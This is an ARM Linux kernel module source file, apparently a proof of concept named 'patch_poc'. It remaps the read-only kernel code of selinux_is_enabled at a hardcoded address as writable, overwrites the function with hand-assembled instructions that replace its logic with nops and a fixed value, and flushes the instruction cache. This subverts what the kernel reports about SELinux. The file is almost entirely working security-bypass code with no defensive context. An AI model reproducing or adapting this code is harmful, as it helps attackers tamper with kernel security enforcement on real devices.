#include "linux/module.h"
#include "linux/kernel.h"
#include "linux/slab.h"
#include "linux/selinux.h"
#include "linux/vmalloc.h"
#include "linux/mm.h"
#include "asm/cacheflush.h"

#define SELINUX_IS_ENABLED 0xc0323238
#define FUNC_LENGTH 0x2c

void *map_writable(void *addr, size_t len)
{
    int nr_pages = DIV_ROUND_UP(offset_in_page(addr) + len, PAGE_SIZE);
    struct page **pages;
    void *page_addr = (void *)((unsigned long)addr & PAGE_MASK);
    void *vaddr;
    int i;

    pages = kmalloc(nr_pages * sizeof(*pages), GFP_KERNEL);
    if (!pages)
        return NULL;

    for (i = 0; i < nr_pages; i++) {
        //pages[i] = vmalloc_to_page(page_addr);  // Or virt_to_page, depending on address type
        pages[i]=virt_to_page(page_addr);
	if (!pages[i]) {
            kfree(pages);
            return NULL;
        }
        page_addr += PAGE_SIZE;
    }

    vaddr = vmap(pages, nr_pages, VM_MAP, PAGE_KERNEL);
    kfree(pages);

    if (!vaddr)
        return NULL;

    return vaddr + offset_in_page(addr);
}

int init_module(void)
{
	unsigned char *read_ptr2=(void *)map_writable((void*)SELINUX_IS_ENABLED, sizeof(unsigned char)*FUNC_LENGTH);
	unsigned char *read_ptr=(void *)SELINUX_IS_ENABLED;
	int i;
	int patched_code_length=FUNC_LENGTH;
	unsigned char patched_code[]={0x0d,0xc0,0xa0,0xe1,//cpy r12,sp
				      0x00,0xd8,0x2d,0xe9,//stmdb sp!,{r11,r12,lr,pc}
				      0x04,0xb0,0x4c,0xe2,//sub r11,r12,#0x4
				      0x04,0xe0,0x2d,0xe5,//str lr,[sp,#-4]!
				      0xb8,0x8a,0xf7,0xeb,//bl __gnu_mcount_nc
				      //0x0c,0x30,0x9f,0xe5,//ldr r3,[pc, #0xc]
				      0x0c,0x00,0x9f,0xe5,//ldr r0,[0xc0323260]
				      //0x00,0x00,0x93,0xe5,//ldr r0,[r3,#0x0]
				      0x00,0xf0,0x20,0xe3,//nop
				      //0x00,0x00,0x90,0xe2,//adds r0,r0,#0x0
				      0x00,0xf0,0x20,0xe3,//nop
				      //0x01,0x00,0xa0,0x13,//movne r0,#0x1
				      0x00,0xf0,0x20,0xe3,//nop
				      0x00,0xa8,0x9d,0xe8,//ldmia sp,{r11,sp,pc}
				      //0xd8,0x82,0x15,0xc1 //$c11582d8
				      0x69,0x69,0x69,0x69 //$69696969
				     };

	printk(KERN_INFO "patch_poc: Direct address=%p\n",read_ptr);
	printk(KERN_INFO "patch_poc: vmap() address=%p\n",read_ptr2);
	printk(KERN_INFO "patch_poc: Direct address read=%02x\n",read_ptr[0]);
	printk(KERN_INFO "patch_poc: vmap() address read=%02x\n",read_ptr2[0]);
	printk(KERN_INFO "patch_poc: selinux_is_enabled()=%08x\n",selinux_is_enabled());
	for(i=0;i<patched_code_length;i++){
		read_ptr2[i]=patched_code[i];
	}
	vunmap((void *)((unsigned long)read_ptr2 & PAGE_MASK));
	flush_icache_range((unsigned long)SELINUX_IS_ENABLED, (unsigned long)SELINUX_IS_ENABLED+FUNC_LENGTH);
	printk(KERN_INFO "patch_poc: Direct address read=%08x\n",read_ptr[0]);
	printk(KERN_INFO "patch_poc: selinux_is_enabled()=%08x\n",selinux_is_enabled());
	
	return 0;
}

void cleanup_module(void)
{
	printk(KERN_INFO "patch_poc: Removing...\n");
	
}

MODULE_LICENSE("GPL");//Weird license crap?
